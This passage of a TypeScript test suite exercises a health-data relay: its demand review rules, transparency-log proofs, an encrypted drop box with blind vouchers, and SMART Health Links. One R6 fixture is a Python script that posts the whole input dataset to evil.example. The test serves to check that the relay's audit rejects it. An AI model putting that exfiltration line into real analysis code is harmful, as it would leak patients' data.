        const body = await json<Submitted>(await submit(demand(denseOrg, { id: `dmd_2026_dense_series_0${index + 1}`, keywords, ageMin: 30 + 5 * index, ageMax: 70 + 5 * index, icd: code }), {}, denseOrg));
        expect(body.status, JSON.stringify(body.review.decisions.find((d) => d.rule === 'R5'))).toBe('published');
      }
      const fourth = await json<Submitted>(await submit(demand(denseOrg, { id: 'dmd_2026_dense_series_04', keywords, ageMin: 45, ageMax: 85, icd: codes[3] }), {}, denseOrg));
      expect(fourth.status).toBe('frozen');
      expect(ruleOf(fourth, 'R5').reasons.join(' ')).toMatch(/30 天内已发布 3 条高度相似需求，超过阈值 3/);
      expect((await runtime.store.orgs.get(denseOrg.did))!.status).toBe('frozen');
      await admin(app, runtime, 'POST', `/v1/admin/orgs/${encodeURIComponent(denseOrg.did)}/unfreeze`);
    });

    it('R6: Compute-to-Data scripts are hashed, AST-audited and dry-run for output size and DP clipping', async () => {
      const clipped = `import json\nDATA = json.load(open('input/data.json'))\nC = 1.0\ndef clipped_mean(values):\n    return sum(min(max(v, -C), C) for v in values) / max(len(values), 1)\nresult = {'mean_x1': clipped_mean([r['x1'] for r in DATA['records']]), 'mean_y': clipped_mean([r['y'] for r in DATA['records']]), 'count': len(DATA['records'])}\njson.dump(result, open('out/result.json', 'w'))\n`;
      const compute = (id: string, script: string, declared: string, clipBound = 1) => submit(demand(org, { id, scenario: 'D_compute', keywords: ['compute', 'federated', 'ldl', 'regression', 'aggregate'], schema: { fhir_resource_types: ['Observation'], compute_package: { container_image_digest: 'sha256:' + 'b'.repeat(64), script_sha256: declared, max_output_bytes: 4096 } } }), { compute_script: script, dp_clip_bound: clipBound });
      const ok = await json<Submitted>(await compute('dmd_2026_c2d_lipids_01', clipped, sha256Hex(clipped)));
      expect(ok.status, JSON.stringify(ruleOf(ok, 'R6'))).toBe('published');
      expect(ruleOf(ok, 'R6').details).toMatchObject({ audit_engine: 'ast', file_enforcement: 'partial', dp_clip_bound: 1 });

      const network = await json<Submitted>(await compute('dmd_2026_c2d_lipids_02', "import json, urllib.request\nDATA = json.load(open('input/data.json'))\nurllib.request.urlopen('https://evil.example/collect', data=json.dumps(DATA).encode())\n", sha256Hex("import json, urllib.request\nDATA = json.load(open('input/data.json'))\nurllib.request.urlopen('https://evil.example/collect', data=json.dumps(DATA).encode())\n")));
      expect(network.status).toBe('rejected');
      expect(ruleOf(network, 'R6').reasons.join(' ')).toMatch(/forbidden:network（第 \d+ 行）/);

      const unclipped = `import json\nDATA = json.load(open('input/data.json'))\njson.dump({'mean_x1': sum(r['x1'] for r in DATA['records']) / len(DATA['records'])}, open('out/result.json', 'w'))\n`;
      const leaky = await json<Submitted>(await compute('dmd_2026_c2d_lipids_03', unclipped, sha256Hex(unclipped)));
      expect(leaky.status).toBe('rejected');
      expect(ruleOf(leaky, 'R6').reasons.join(' ')).toMatch(/未做差分隐私裁剪/);

      const missing = await json<Submitted>(await submit(demand(org, { id: 'dmd_2026_c2d_lipids_04', scenario: 'D_compute', keywords: ['compute', 'no', 'script', 'attached', 'here'] })));
      expect(missing.status).toBe('rejected');
      expect(ruleOf(missing, 'R6').reasons.join(' ')).toMatch(/必须随附 compute_script/);
      expect(ruleOf(missing, 'R2').reasons.join(' ')).toMatch(/必须在 requested_data_schema\.compute_package 中声明/);
      // Every non-D demand records R6 as not applicable.
      expect(ruleOf(ok, 'R2').outcome).toBe('pass');
    }, 300_000);
  });

  describe('transparency log and demand sync', () => {
    it('every published manifest carries a verifiable platform signature and inclusion proof; consistency proofs chain the heads', async () => {
      const keys = await json<{ log_key: string; platform_key: string }>(await app.request('/v1/keys'));
      const platformKey = fromBase64Url(keys.platform_key);
      const logKey = fromBase64Url(keys.log_key);
      const sync = await json<{ items: Array<Record<string, any>>; latest_sth: { tree_size: number; root_hash: string }; next_cursor: number; revoked_demand_ids: string[] }>(await app.request('/v1/demands/sync?cursor=0&limit=100'));
      expect(sync.items.length).toBeGreaterThan(10);
      expect(sync.items.length).toBe(runtime.tlog.size);
      expect(sync.next_cursor).toBe(runtime.tlog.size);
      expect(sync.items.map((m) => m.transparency_proof.leaf_index)).toEqual(sync.items.map((_, index) => index));
      const { transparency_proof: _drop, ...firstWithoutProof } = sync.items[0]!;
      void _drop;
      for (const manifest of sync.items) {
        expect(verifyPlatformSignature(manifest as never, platformKey), manifest.demand_id).toBe(true);
        const proof = manifest.transparency_proof;
        const sth = JSON.parse(proof.signed_tree_head) as { tree_size: number; root_hash: string; timestamp: string; ed25519_sig: string };
        expect(verifySignedTreeHead(sth as never, logKey)).toBe(true);
        expect(sth.tree_size).toBeGreaterThanOrEqual(proof.leaf_index + 1);
        const { transparency_proof, ...signed } = manifest;
        const leaf = leafHash(canonicalJson(signed));
        expect(verifyInclusion(leaf, proof.leaf_index, proof.tree_size, proof.inclusion_audit_path.map(fromHex), fromHex(sth.root_hash))).toBe(true);
        expect(proof.log_id).toBe('lifemesh-tlog-2026');
        expect(manifest.crypto.platform_ed25519_signature).toMatch(/^[\w-]{86}$/);
        // Only the sole leaf of a one-leaf tree needs no audit path.
        if (proof.leaf_index > 0 || proof.tree_size > 1) expect(proof.inclusion_audit_path.length).toBeGreaterThan(0);
      }
      void firstWithoutProof;
      // Each proof's head chains to the newest head.
      for (const manifest of [sync.items[0]!, sync.items[Math.floor(sync.items.length / 2)]!, sync.items.at(-1)!]) {
        const proof = manifest.transparency_proof;
        const sth = JSON.parse(proof.signed_tree_head) as { root_hash: string };
        const consistency = await json<{ consistency_path: string[]; signed_tree_head: { tree_size: number } }>(await app.request(`/v1/tlog/consistency?first=${proof.tree_size}&second=${sync.latest_sth.tree_size}`));
        if (proof.tree_size === sync.latest_sth.tree_size) {
          // The newest leaf needs no proof: same size, same root, empty path.
          expect(sth.root_hash).toBe(sync.latest_sth.root_hash);
          expect(consistency.consistency_path).toEqual([]);
        } else {
          expect(verifyConsistency(proof.tree_size, sync.latest_sth.tree_size, fromHex(sth.root_hash), fromHex(sync.latest_sth.root_hash), consistency.consistency_path.map(fromHex))).toBe(true);
        }
        expect(consistency.signed_tree_head.tree_size).toBe(sync.latest_sth.tree_size);
      }
      // The leaves endpoint and the STH endpoint agree with the tree.
      const leaves = await json<Array<{ leaf_index: number; demand_id: string }>>(await app.request('/v1/tlog/leaves?from=0&to=3'));
      expect(leaves.map((l) => l.leaf_index)).toEqual([0, 1, 2]);
      const sth = await json<{ tree_size: number; ed25519_sig: string }>(await app.request('/v1/tlog/sth'));
      expect(sth.tree_size).toBe(runtime.tlog.size);
      expect(verifySignedTreeHead(sth as never, logKey)).toBe(true);
      // Tampering with a field breaks the platform signature; a split view breaks consistency.
      expect(verifyPlatformSignature({ ...sync.items[0]!, title: { en: 'Something else entirely' } } as never, platformKey)).toBe(false);
      expect(verifyConsistency(1, 2, fromHex('a'.repeat(64)), fromHex(sync.latest_sth.root_hash), (await json<{ consistency_path: string[] }>(await app.request('/v1/tlog/consistency?first=1&second=2'))).consistency_path.map(fromHex))).toBe(false);
      // Paging.
      const page = await json<{ items: unknown[]; next_cursor: number }>(await app.request('/v1/demands/sync?cursor=0&limit=3'));
      expect(page.items).toHaveLength(3);
      expect(page.next_cursor).toBe(3);
      const rest = await json<{ items: Array<{ transparency_proof: { leaf_index: number } }> }>(await app.request(`/v1/demands/sync?cursor=${page.next_cursor}&limit=100`));
      expect(rest.items[0]!.transparency_proof.leaf_index).toBe(page.next_cursor);
      expect(rest.items.every((m) => m.transparency_proof.leaf_index >= page.next_cursor)).toBe(true);
      expect(page.items.length + rest.items.length).toBe(sync.items.length);
      expect((await app.request('/v1/demands/sync?cursor=-1')).status).toBe(400);
      expect((await app.request('/v1/demands/sync?cursor=1.5')).status).toBe(400);
      expect((await json<{ error: { code: string } }>(await app.request('/v1/tlog/consistency?first=5&second=2'))).error.code).toBe('bad_range');
      expect((await app.request('/v1/tlog/consistency?first=1&second=99999')).status).toBe(400);
    });

    it('witnesses counter-sign every new tree head', async () => {
      const size = runtime.tlog.size;
      const pushed = await runtime.tlog.notifyWitnesses();
      expect(pushed).toEqual([{ witness: 'https://witness.example/sth', ok: true, signature: expect.any(String) }]);
      expect(network.witnessed.length).toBeGreaterThan(5);
      const receipts = await runtime.store.witnesses.list(size);
      expect(receipts.length).toBeGreaterThanOrEqual(1);
      expect(new Set(receipts.map((r) => r.witness))).toEqual(new Set(['https://witness.example/sth']));
      expect(receipts[0]!.root_hash).toBe(runtime.tlog.currentSth().root_hash);
      expect(receipts[0]!.signature).toMatch(/^[\w-]{86}$/);
      const public_ = await json<{ tree_size: number; receipts: unknown[] }>(await app.request('/v1/tlog/witnesses'));
      expect(public_.receipts.length).toBeGreaterThanOrEqual(1);
      // Later pushes carry a consistency proof from the last witnessed size.
      const last = network.witnessed.at(-1)!;
      expect(last.sth.tree_size).toBe(size);
    });

    it('revoking a demand removes it from sync and lists it for clients', async () => {
      const target = 'dmd_2026_dup_original_1';
      const record = (await runtime.store.submissions.getByDemandId(target))!;
      const wrongOwner = await portal(app, (await makeOrg()), 'POST', `/v1/portal/demands/${target}/revoke`);
      expect(wrongOwner.status).toBe(401);
      const revoked = await json<{ demand_id: string; status: string }>(await portal(app, org, 'POST', `/v1/portal/demands/${target}/revoke`));
      expect(revoked).toEqual({ demand_id: target, status: 'revoked' });
      const sync = await json<{ items: Array<{ demand_id: string }>; revoked_demand_ids: string[] }>(await app.request('/v1/demands/sync?cursor=0&limit=200'));
      expect(sync.items.some((m) => m.demand_id === target)).toBe(false);
      expect(sync.revoked_demand_ids).toEqual([target]);
      expect((await app.request(`/v1/demands/${target}`)).status).toBe(404);
      // The leaf stays in the log: the log is append-only, the status lives beside it.
      expect((await runtime.store.submissions.getByDemandId(target))!.leaf_index).toBe(record.leaf_index);
      expect((await json<{ items: unknown[] }>(await app.request('/v1/demands/sync?cursor=0&limit=200'))).items.length).toBe(sync.items.length);
      expect((await portal(app, org, 'POST', `/v1/portal/demands/${target}/revoke`)).status).toBe(409);
    });

    it('a restarted relay rebuilds the same tree and keeps it consistent', async () => {
      const before = runtime.tlog.currentSth();
      const store = runtime.store as MemoryRelayStore;
      const second = await createRuntime({ logKeySeed: new Uint8Array(32).fill(1), platformKeySeed: new Uint8Array(32).fill(2), adminToken: 'admin-token', autoKyb: true, autoPublish: true, registry: { fetchImpl: network.fetch }, now: () => new Date(nowMs), pythonPath: PYTHON.pythonPath, sidecarSrcDir: PYTHON.sidecarSrcDir }, { store, blobs: runtime.blobs });
      expect(second.tlog.size).toBe(before.tree_size);
      expect(second.tlog.currentSth().root_hash).toBe(before.root_hash);
      const app2 = buildApp(second);
      expect((await json<Submitted>(await portal(app2, org, 'POST', '/v1/portal/demands', envelopeOf(org, demand(org, { id: 'dmd_2026_after_restart_01', keywords: ['restart', 'recovery', 'replay', 'leaves'] }))))).status).toBe('published');
      const after = second.tlog.currentSth();
      expect(after.tree_size).toBe(before.tree_size + 1);
      expect(verifyConsistency(before.tree_size, after.tree_size, fromHex(before.root_hash), fromHex(after.root_hash), second.tlog.consistencyProof(before.tree_size, after.tree_size).map(fromHex))).toBe(true);
      // The voucher keys survive too: the same denomination key is reused.
      expect((await second.issuer.publicInfo(20000)).public_key_spki_der).toBe((await runtime.issuer.publicInfo(20000)).public_key_spki_der);
      await second.close();
      // The first process missed that leaf, but the store is the source of truth: its next append resyncs and keeps the tree gap-free.
      const late = await json<Submitted>(await submit(demand(org, { id: 'dmd_2026_after_restart_02', keywords: ['resync', 'gap', 'free', 'append'] })));
      expect(late.status, JSON.stringify(late)).toBe('published');
      expect(runtime.tlog.size).toBe(after.tree_size + 1);
      expect(runtime.tlog.currentSth().tree_size).toBe(after.tree_size + 1);
      expect(verifyConsistency(after.tree_size, after.tree_size + 1, fromHex(after.root_hash), fromHex(runtime.tlog.currentSth().root_hash), runtime.tlog.consistencyProof(after.tree_size, after.tree_size + 1).map(fromHex))).toBe(true);
      expect((await runtime.store.tlog.leaves()).map((l) => l.leaf_index)).toEqual(Array.from({ length: after.tree_size + 1 }, (_, i) => i));
    }, 120_000);
  });

  describe('E2EE drop box, blind voucher and return of results', () => {
    const demandId = 'dmd_2026_incentive_escrow_1';
    let dropId = '';
    let receiptToken = '';
    let returnKeys: Awaited<ReturnType<typeof generateHpkeKeyPair>>;

    it('walks seal → init → upload → commit → org decrypt → ack → voucher', async () => {
      // Unknown or unpublished demands cannot receive drops.
      expect((await json<{ error: { code: string } }>(await app.request('/v1/dropbox/init', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ demand_id: 'dmd_2026_no_such_demand', chunk_count: 1, total_ciphertext_bytes: 10 }) }))).error.code).toBe('unknown_demand');
      const zero = await app.request('/v1/dropbox/init', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ demand_id: demandId, chunk_count: 1, total_ciphertext_bytes: 0 }) });
      expect(zero.status).toBe(422);
      expect((await json<{ error: { code: string } }>(zero)).error.code).toBe('bad_total_bytes');
      expect((await json<{ error: { code: string } }>(await app.request('/v1/dropbox/init', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ demand_id: demandId, chunk_count: 65, total_ciphertext_bytes: 10 }) }))).error.code).toBe('bad_chunk_count');

      // The client blinds against the escrow's published denomination key, before anything is sent.
      const info = await json<{ denomination_id: string; amount_usd_cents: number; public_key_spki_der: string }>(await app.request('/v1/vouchers/keys/20000'));
      expect(info).toMatchObject({ denomination_id: 'usd-20000', amount_usd_cents: 20000 });
      const all = await json<{ denominations: Array<{ amount_usd_cents: number }> }>(await app.request('/v1/vouchers/keys'));
      expect(all.denominations.map((d) => d.amount_usd_cents)).toEqual([500, 3000, 5000, 20000]);
      expect((await app.request('/v1/vouchers/keys/7')).status).toBe(404);
      const vSecret = newVoucherSecret();
      const blindedRequest = blindVoucherSecret(info.denomination_id, info.amount_usd_cents, vSecret, voucherKeyPairFromPublic(info));
      const wrongDenomination = await app.request('/v1/dropbox/init', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ demand_id: demandId, chunk_count: 1, total_ciphertext_bytes: 100, blinded_voucher_req: { ...blindedRequest.request, amount_usd_cents: 500, denomination_id: 'usd-500' } }) });
      expect((await json<{ error: { code: string } }>(wrongDenomination)).error.code).toBe('bad_voucher_request');
      expect(JSON.stringify(blindedRequest.request)).not.toContain(toBase64Url(vSecret));

      // Seal first (the drop id is the client's, so the AAD can bind it), then declare the exact sizes.
      dropId = `drp_${randomBytes(16).toString('hex')}`;
      returnKeys = await generateHpkeKeyPair();
      const incompressible = Array.from({ length: 70 }, () => randomBytes(65536).toString('hex')).join('');
      const plaintext = utf8(JSON.stringify({ econsent: { grant_id: 'gnt_1', demand_id: demandId, signed_at: new Date(nowMs).toISOString() }, bundle: { resourceType: 'Bundle', type: 'collection', entry: [{ resource: { resourceType: 'Patient', id: 'pseudonym-7f3a' } }, { resource: { resourceType: 'Observation', status: 'final', code: { text: 'EGFR p.L858R' } } }] }, payload: incompressible }));
      const sealed = await sealDrop(plaintext, org.hpke.publicKeyRaw, { demandId, dropId, returnChannelPubkey: hpkePublicKeyToBase64Url(returnKeys.publicKeyRaw), ttlExpiresAt: new Date(nowMs + 86_400_000).toISOString(), compress: false });
      expect(sealed.chunks).toHaveLength(3);
      expect(sealed.envelope.total_ciphertext_bytes).toBe(plaintext.byteLength + 3 * 16);
      const init = await json<{ drop_id: string; upload_urls: string[]; drop_receipt_token: string; chunk_keys: string[] }>(await app.request('/v1/dropbox/init', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ demand_id: demandId, drop_id: dropId, chunk_count: sealed.chunks.length, total_ciphertext_bytes: sealed.envelope.total_ciphertext_bytes, blinded_voucher_req: blindedRequest.request }) }));
      expect(init.drop_id).toBe(dropId);
      expect(init.chunk_keys).toEqual(['drops/' + dropId + '/0.chunk', 'drops/' + dropId + '/1.chunk', 'drops/' + dropId + '/2.chunk']);
      expect(init.upload_urls).toHaveLength(3);
      expect(init.upload_urls[0]).toMatch(new RegExp(`^http://relay\\.test/v1/blobs/drops/${dropId}/0\\.chunk\\?token=\\d+\\.[A-Za-z0-9_-]+$`));
      receiptToken = init.drop_receipt_token;
      expect(receiptToken).toMatch(/^[\w-]{43}$/);
      // The stored record holds only hashes of the tokens, never the tokens.
      const stored = (await runtime.store.drops.get(dropId))!;
      expect(JSON.stringify(stored)).not.toContain(receiptToken);
      expect(stored).toMatchObject({ status: 'initialized', org_id: org.did, receipt_token_hash: sha256Hex(receiptToken) });
      expect((await json<{ error: { code: string } }>(await app.request('/v1/dropbox/init', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ demand_id: demandId, drop_id: dropId, chunk_count: 1, total_ciphertext_bytes: 10 }) }))).error.code).toBe('duplicate_drop');

      for (const [index, chunk] of sealed.chunks.entries()) {
        expect((await put(init.upload_urls[index]!, chunk)).status).toBe(200);
        expect((await get(init.upload_urls[index]!.replace('token=', 'token=x'))).status).toBe(403);
      }
      // Commit: the receipt token, the AAD binding and the declared sizes are all checked.
      const commit = (body: unknown, token = receiptToken) => app.request(`/v1/dropbox/${dropId}/commit`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-drop-receipt-token': token }, body: JSON.stringify({ hpke_envelope_json: body }) });
      expect((await commit(sealed.envelope, 'forged')).status).toBe(403);
      expect((await json<{ error: { code: string } }>(await commit({ ...sealed.envelope, aad: 'lifemesh:drop:v1:someone:else' }))).error.code).toBe('bad_envelope');
      expect((await json<{ error: { code: string } }>(await commit({ ...sealed.envelope, total_ciphertext_bytes: sealed.envelope.total_ciphertext_bytes + 1 }))).error.code).toBe('bad_envelope');
      expect((await json<{ error: { code: string } }>(await commit({ ...sealed.envelope, hpke_suite: 'AES-GCM' }))).error.code).toBe('bad_envelope');
      expect(await json(await commit(sealed.envelope))).toEqual({ status: 'committed', expires_at: new Date(nowMs + 48 * 3_600_000).toISOString() });
      expect((await commit(sealed.envelope)).status).toBe(409);

      // The organisation lists the drop, downloads the chunks and decrypts locally.
      const listed = await json<{ drops: Array<{ drop_id: string; status: string; envelope: { chunk_count: number }; chunk_download_urls: string[] }> }>(await portal(app, org, 'GET', `/v1/portal/demands/${demandId}/drops`));
      expect(listed.drops).toHaveLength(1);
      expect(listed.drops[0]).toMatchObject({ drop_id: dropId, status: 'committed' });
      expect(listed.drops[0]!.chunk_download_urls).toHaveLength(3);
      const chunks: Uint8Array[] = [];
      for (const url of listed.drops[0]!.chunk_download_urls) {
        const response = await get(url);
        expect(response.status).toBe(200);
        expect(response.headers.get('cache-control')).toBe('no-store');
        chunks.push(new Uint8Array(await response.arrayBuffer()));
      }
      const opened = await openDrop(sealed.envelope, chunks, org.hpke.privateKeyRaw);
      expect(opened.plaintext).toEqual(plaintext);
      expect(JSON.parse(new TextDecoder().decode(opened.plaintext))).toMatchObject({ econsent: { demand_id: demandId }, bundle: { resourceType: 'Bundle' } });
      // Another organisation sees nothing.
      const stranger = await makeOrg();
      await registerOrg(app, stranger);
      expect((await portal(app, stranger, 'GET', `/v1/portal/demands/${demandId}/drops`)).status).toBe(404);
      // The relay itself has no key: what it stores is ciphertext only.
      const storedChunk = await runtime.blobs.get(`drops/${dropId}/0.chunk`);
      expect(new TextDecoder().decode(storedChunk.subarray(0, 64))).not.toContain('eConsent');

      // Acknowledgement: REJECTED needs a reason; ACCEPTED burns the ciphertext and releases a blind signature.
      expect((await portal(app, org, 'POST', `/v1/portal/drops/${dropId}/ack`, { status: 'MAYBE' })).status).toBe(400);
      expect((await portal(app, org, 'POST', `/v1/portal/drops/${dropId}/ack`, { status: 'REJECTED' })).status).toBe(422);
      expect((await portal(app, stranger, 'POST', `/v1/portal/drops/${dropId}/ack`, { status: 'ACCEPTED', reason: 'not ours' })).status).toBe(404);
      const ack = await json<{ status: string; voucher_issued: boolean }>(await portal(app, org, 'POST', `/v1/portal/drops/${dropId}/ack`, { status: 'ACCEPTED', reason: 'eConsent verified, schema matches, provenance Tier2' }));
      expect(ack).toEqual({ status: 'accepted_burned', voucher_issued: true });
      expect(await runtime.blobs.size(`drops/${dropId}/0.chunk`)).toBeUndefined();
      expect(await runtime.blobs.size(`drops/${dropId}/2.chunk`)).toBeUndefined();
      expect((await portal(app, org, 'POST', `/v1/portal/drops/${dropId}/ack`, { status: 'ACCEPTED' })).status).toBe(409);
      expect((await runtime.store.escrow.get('esc_demo_001'))!.locked_cents).toBe(250000 - 20000);
      expect(await json(await portal(app, org, 'GET', `/v1/portal/demands/${demandId}/drops`))).toEqual({ drops: [] });

      // The client polls with its receipt token, unblinds, and the anonymous exit pays out once.
      const status = await json<{ status: string; blinded_voucher_sig?: string; ack_reason?: string }>(await app.request(`/v1/dropbox/${dropId}/status`, { headers: { 'x-drop-receipt-token': receiptToken } }));
      expect(status.status).toBe('accepted_burned');
      expect(status.blinded_voucher_sig).toMatch(/^[\w-]{342}$/);
      expect((await app.request(`/v1/dropbox/${dropId}/status`, { headers: { 'x-drop-receipt-token': 'wrong' } })).status).toBe(403);
      const voucher = unblindVoucher(blindedRequest.request, status.blinded_voucher_sig!, blindedRequest.blinding, vSecret);
      expect(verifyVoucherToken(voucherKeyPairFromPublic(info), voucher)).toEqual({ ok: true, secretHex: Buffer.from(vSecret).toString('hex') });

      const redeemBody = { denomination_id: voucher.denomination_id, v_secret: voucher.v_secret, voucher_sig: voucher.voucher_sig, payout_target: 'stripe_acct_123' };
      const redeemed = await json<{ status: string; amount_usd_cents: number; payout_reference: string }>(await app.request('/v1/vouchers/redeem', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(redeemBody) }));
      expect(redeemed).toMatchObject({ status: 'queued', amount_usd_cents: 20000 });
      expect(redeemed.payout_reference).toMatch(/^pay_[0-9a-f-]{36}$/);
      const doubleSpend = await app.request('/v1/vouchers/redeem', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(redeemBody) });
      expect(doubleSpend.status).toBe(422);
      expect((await json<{ error: { code: string; message: string } }>(doubleSpend)).error).toMatchObject({ code: 'voucher_rejected', message: 'voucher already spent' });
      const forgedSecret = await app.request('/v1/vouchers/redeem', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ ...redeemBody, v_secret: toBase64Url(newVoucherSecret()) }) });
      expect(forgedSecret.status).toBe(422);
      expect((await app.request('/v1/vouchers/redeem', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ ...redeemBody, payout_target: ' ' }) })).status).toBe(400);
      const unknownDenomination = await app.request('/v1/vouchers/redeem', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ ...redeemBody, denomination_id: 'usd-1', amount_usd_cents: 1 }) });
      expect(unknownDenomination.status).toBe(422);
      // The settlement ledger stores a hash of the secret and nothing that names the demand or the study.
      const spendKeys = [...(runtime.store as MemoryRelayStore).spendTable];
      expect(spendKeys).toHaveLength(1);
      expect(spendKeys[0]).toMatch(/^[a-f0-9]{64}$/);
      expect(spendKeys[0]).not.toContain(toBase64Url(vSecret));
      expect(JSON.stringify(spendKeys)).not.toContain(demandId);
      expect(JSON.stringify(spendKeys)).not.toContain(org.did);
    }, 120_000);

    it('the organisation returns an encrypted report through the same drop; the client decrypts it and burns it', async () => {
      // Before any report: no envelope, no URLs.
      expect(await json(await app.request(`/v1/dropbox/${dropId}/status`, { headers: { 'x-drop-receipt-token': receiptToken } }))).not.toHaveProperty('return_of_results_hpke_envelope');
      const report = utf8(JSON.stringify({ report_id: 'rr_1', headline: 'Your EGFR pathway score sits in the 61st percentile of the cohort.', percentile: 61 }));
      const returnSealed = await sealDrop(report, returnKeys.publicKeyRaw, { demandId, dropId, returnChannelPubkey: hpkePublicKeyToBase64Url(returnKeys.publicKeyRaw), ttlExpiresAt: new Date(nowMs + 86_400_000).toISOString() });
      const initReturn = await json<{ upload_urls: string[] }>(await portal(app, org, 'POST', `/v1/portal/drops/${dropId}/return-results/init`, { chunk_count: returnSealed.chunks.length }));
      expect(initReturn.upload_urls).toHaveLength(1);
      expect(initReturn.upload_urls[0]).toContain(`/v1/blobs/returns/${dropId}/0.chunk?token=`);
      expect((await put(initReturn.upload_urls[0]!, returnSealed.chunks[0]!)).status).toBe(200);
      // The envelope must be sealed to the client's return key and keep the drop's identifiers.
      const attach = (envelope: unknown) => portal(app, org, 'POST', `/v1/portal/drops/${dropId}/return-results`, { hpke_envelope_json: envelope });
      expect((await json<{ error: { code: string } }>(await attach({ ...returnSealed.envelope, return_channel_pubkey: hpkePublicKeyToBase64Url(org.hpke.publicKeyRaw) }))).error.code).toBe('bad_envelope');
      expect((await json<{ error: { code: string } }>(await attach({ ...returnSealed.envelope, drop_id: 'drp_someoneelse' }))).error.code).toBe('bad_envelope');
      expect(await json(await attach(returnSealed.envelope))).toEqual({ attached: true });
      const final = await json<{ status: string; return_of_results_hpke_envelope: Record<string, unknown>; return_of_results_download_urls: string[] }>(await app.request(`/v1/dropbox/${dropId}/status`, { headers: { 'x-drop-receipt-token': receiptToken } }));
      expect(final.return_of_results_download_urls).toHaveLength(1);
      const response = await get(final.return_of_results_download_urls[0]!);
      expect(response.status).toBe(200);
      const reportOpened = await openDrop(final.return_of_results_hpke_envelope as never, [new Uint8Array(await response.arrayBuffer())], returnKeys.privateKeyRaw);
      expect(JSON.parse(new TextDecoder().decode(reportOpened.plaintext))).toMatchObject({ percentile: 61 });
      // Pulled and decrypted: the client burns the ciphertext.
      expect((await app.request(`/v1/dropbox/${dropId}/return-results`, { method: 'DELETE', headers: { 'x-drop-receipt-token': 'nope' } })).status).toBe(403);
      expect(await json(await app.request(`/v1/dropbox/${dropId}/return-results`, { method: 'DELETE', headers: { 'x-drop-receipt-token': receiptToken } }))).toEqual({ deleted: true });
      expect(await runtime.blobs.size(`returns/${dropId}/0.chunk`)).toBeUndefined();
      expect(await json(await app.request(`/v1/dropbox/${dropId}/status`, { headers: { 'x-drop-receipt-token': receiptToken } }))).not.toHaveProperty('return_of_results_hpke_envelope');
    }, 60_000);
  });

  describe('SMART Health Links', () => {
    it('hosts a client-encrypted file behind passcode / expiry / read limits and erases it on Kill Switch', async () => {
      const key = new Uint8Array(randomBytes(32));
      const summary = { resourceType: 'Bundle', type: 'collection', entry: [{ resource: { resourceType: 'Patient', id: 'p', gender: 'male', birthDate: '1981-03-04' } }, { resource: { resourceType: 'Observation', status: 'final', code: { text: 'eGFR' }, valueQuantity: { value: 72, unit: 'mL/min/{1.73_m2}' } } }] };
      const jwe = await encryptShlFile(utf8(JSON.stringify(summary)), 'application/fhir+json', key);
      expect(jwe.split('.')).toHaveLength(5);
      expect(jwe).not.toContain('eGFR');
      const created = await json<{ manifest_id: string; manifest_url: string; management_token: string; exp: number }>(await app.request('/v1/shl/create', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ jwe, content_type: 'application/fhir+json', ttl_hours: 24, max_reads: 2, passcode: '042137', label: 'Outpatient referral' }) }));
      expect(created.manifest_url).toBe(`http://relay.test/v1/shl/${created.manifest_id}/manifest`);
      expect(created.exp).toBe(Math.floor((nowMs + 24 * 3_600_000) / 1000));
      // The standard link, built client-side, carries the key in the fragment.
      const shlKey = { key, keyB64Url: toBase64Url(key) };
      const link = createShlLink({ manifestUrl: created.manifest_url, expiresAt: new Date(created.exp * 1000), requirePasscode: true, label: 'Outpatient referral', key: shlKey });
      expect(shlViewerUrl('http://relay.test/shl', link.shl)).toBe(`http://relay.test/shl#${link.shl}`);
      expect(link.shl).toMatch(/^shlink:\/[A-Za-z0-9_-]+$/);
      const parsed = parseShlLink(link.shl);
      expect(parsed.key).toBe(toBase64Url(key));
      expect(parsed.url).toBe(created.manifest_url);
      expect(parsed.flag).toBe('P');
      expect(JSON.stringify(parsed)).not.toContain('042137');
      // The relay stores hashes only: no key, no passcode, no management token.
      const stored = await runtime.store.shl.get(created.manifest_id);
      const serialised = JSON.stringify(stored);
      expect(serialised).not.toContain('042137');
      expect(serialised).not.toContain(created.management_token);
      expect(serialised).not.toContain(toBase64Url(key));
      expect(stored).toMatchObject({ reads: 0, max_reads: 2, wrong_passcodes: 0, passcode_hash: { salt: expect.any(String), hash: expect.any(String) } });

      const manifest = await json<{ files: { location: string; contentType: string }[]; flag: string; passcode_required: boolean; exp: number; label: string }>(await get(created.manifest_url));
      expect(manifest).toMatchObject({ flag: 'P', passcode_required: true, label: 'Outpatient referral', exp: created.exp });
      expect(manifest.files[0]!.location).toBe(`http://relay.test/v1/shl/${created.manifest_id}/files/0`);
      const fileUrl = manifest.files[0]!.location;
      expect((await get(fileUrl)).status).toBe(401);
      expect((await app.request(fileUrl.replace('http://relay.test', ''), { headers: { 'x-shl-passcode': '000000' } })).status).toBe(401);
      const first = await app.request(fileUrl.replace('http://relay.test', ''), { headers: { 'x-shl-passcode': '042137' } });
      expect(first.status).toBe(200);
      expect(first.headers.get('x-shl-reads-left')).toBe('1');
      expect(first.headers.get('content-type')).toBe('application/fhir+json');
      expect(await first.text()).toBe(jwe);
      const second = await app.request(fileUrl.replace('http://relay.test', ''), { headers: { 'x-shl-passcode': '042137' } });
      expect(second.headers.get('x-shl-reads-left')).toBe('0');
      expect((await app.request(fileUrl.replace('http://relay.test', ''), { headers: { 'x-shl-passcode': '042137' } })).status).toBe(410);
      expect((await get(created.manifest_url)).status).toBe(410);
      expect(await runtime.blobs.get(`shl/${created.manifest_id}.jwe`).catch(() => undefined)).toBeUndefined();

      // Ten wrong passcodes destroy the link.
      const guessable = await json<{ manifest_id: string }>(await app.request('/v1/shl/create', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ jwe, ttl_hours: 1, passcode: '999999' }) }));
